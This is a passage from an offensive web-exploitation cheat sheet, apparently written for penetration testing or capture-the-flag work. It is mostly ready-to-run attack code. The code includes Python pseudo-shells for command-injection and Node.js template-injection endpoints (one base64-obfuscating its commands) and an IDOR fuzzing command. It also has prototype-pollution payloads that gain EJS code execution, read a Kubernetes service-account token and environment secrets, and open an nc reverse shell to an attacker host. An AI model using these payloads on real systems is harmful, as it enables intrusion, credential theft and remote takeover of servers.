> Confirm by testing the actual authorization boundary (e.g. an `/admin/...` endpoint), not just that the app "accepts" the malformed token — some apps decode-and-trust for display but still gate real actions elsewhere.

## Generic GET-param RCE — persistent pseudo-shell (client-side cwd tracking)
For a `?cmd=` (or similar) endpoint where the backend spawns a NEW shell process per request (no `cd` state persists server-side):
```python
#!/usr/bin/env python3
import requests

HOST = "http://<target>"
ENDPOINT = "/api/admin/<endpoint>"
HEADERS = {"Cookie": "<auth-cookie>"}

def send(cmd: str) -> dict:
    resp = requests.get(f"{HOST}{ENDPOINT}", params={"cmd": cmd}, headers=HEADERS, timeout=15)
    resp.raise_for_status()
    return resp.json()   # adjust to actual response shape ({"stdout":...,"stderr":...,"exitCode":...})

def main() -> None:
    cwd = send("pwd")["stdout"].strip()
    print(f"connected — {cwd}")
    while True:
        cmd = input(f"www-data@target:{cwd}$ ").strip()
        if cmd in ("exit", "quit"):
            break
        if cmd.startswith("cd "):
            data = send(f"cd {cwd} && cd {cmd[3:].strip()} && pwd")
            if data.get("exitCode") == 0:
                cwd = data["stdout"].strip()
            else:
                print(data.get("stderr") or "cd failed")
            continue
        data = send(f"cd {cwd} && {cmd}")
        print(data.get("stdout") or data.get("stderr") or "")

if __name__ == "__main__":
    main()
```
> Key idea: prepend `cd <tracked_cwd> &&` to every command client-side, and intercept `cd` specially to update the tracked path via a follow-up `pwd` — the ONLY way to fake a persistent shell when the backend has no session state.

---

## IDOR — Insecure Direct Object Reference

```bash
ffuf -u "http://<target>/api/users/FUZZ" -w /usr/share/wordlists/seclists/Fuzzing/4-digits-0009.txt
```

> Common targets: password reset, profile data, file download, order history, admin functions.

---

## SSTI / SSJI — Node.js Template Injection → RCE

**Attack chain:**
```
IDOR → admin access → admin panel feature (report gen, preview, export) → SSTI → RCE
```

### Detect — probe with template syntax
```
{{7*7}}          → Handlebars / Nunjucks / Twig
#{7*7}           → Pug / Slim
${7*7}           → EJS / template literals
<%= 7*7 %>       → EJS
```

### RCE payload (Node.js)
```
global.process.mainModule.require("child_process").execSync("id").toString()
```

### Python pseudo-shell for SSJI endpoint
```python
#!/usr/bin/env python3
import requests, base64
from bs4 import BeautifulSoup

URL = "http://<target>/admin/reports"

def execute(cmd):
    cmd_b64 = base64.b64encode(f"{cmd} 2>&1 || true".encode()).decode()
    payload = (
        f'global.process.mainModule.require("child_process")'
        f'.execSync("echo {cmd_b64}|base64 -d|sh").toString()'
    )
    resp = requests.post(URL, data={"template": payload}, timeout=15)
    soup = BeautifulSoup(resp.text, "html.parser")
    pre = soup.find("pre", class_="mb-0")
    return pre.get_text().strip() if pre else "[no output]"

while True:
    cmd = input("$ ").strip()
    if cmd == "exit": break
    if cmd: print(execute(cmd))
```

---

## Prototype Pollution (Node.js)

### Confirm pollution is working
```bash
curl -s -X PATCH /api/<endpoint> \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"testpwned": "yes"}}'

# Alternative if __proto__ is filtered:
# {"constructor": {"prototype": {"testpwned": "yes"}}}
```

### EJS RCE via polluted outputFunctionName
```json
{
  "__proto__": {
    "outputFunctionName": "x;require('child_process').execSync('id 1>&2; exit 1')//",
    "cache": false
  }
}
```

### EJS RCE — Python interactive shell
```python
import requests, base64, re
from html import unescape

def execute(cmd, patch_url, trigger_url, cookie):
    cmd_b64 = base64.b64encode(f"{cmd} 1>&2; exit 1".encode()).decode()
    js = f"x;process.mainModule.require('child_process').execSync(Buffer.from('{cmd_b64}','base64').toString())//"
    payload = {"__proto__": {"outputFunctionName": js, "cache": False}}
    headers = {"Cookie": cookie}
    requests.patch(patch_url, json=payload, headers=headers)
    resp = requests.get(trigger_url, headers=headers)
    html = re.sub(r'<br\s*/?>', '\n', resp.text)
    text = unescape(re.sub(r'<[^>]+>', '', html)).replace('\xa0', ' ')
    m = re.search(r'Command failed:.+?\n(.*?)\n\s+at\s', text, re.DOTALL)
    return m.group(1).strip() if m else "[no output]"
```

### Read files via error reflection (blind RCE)
```json
{"__proto__": {"outputFunctionName": "x;require('child_process').execSync('cat /var/run/secrets/kubernetes.io/serviceaccount/token 1>&2; exit 1')//", "cache": false}}
{"__proto__": {"outputFunctionName": "x;require('child_process').execSync('env 1>&2; exit 1')//", "cache": false}}
```

### Reverse shell — use exec not execSync
```json
{"__proto__": {"outputFunctionName": "x;require('child_process').exec('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <IP> <PORT> >/tmp/f').toString()//"}}
```

```bash
nc -lvnp <PORT>
```

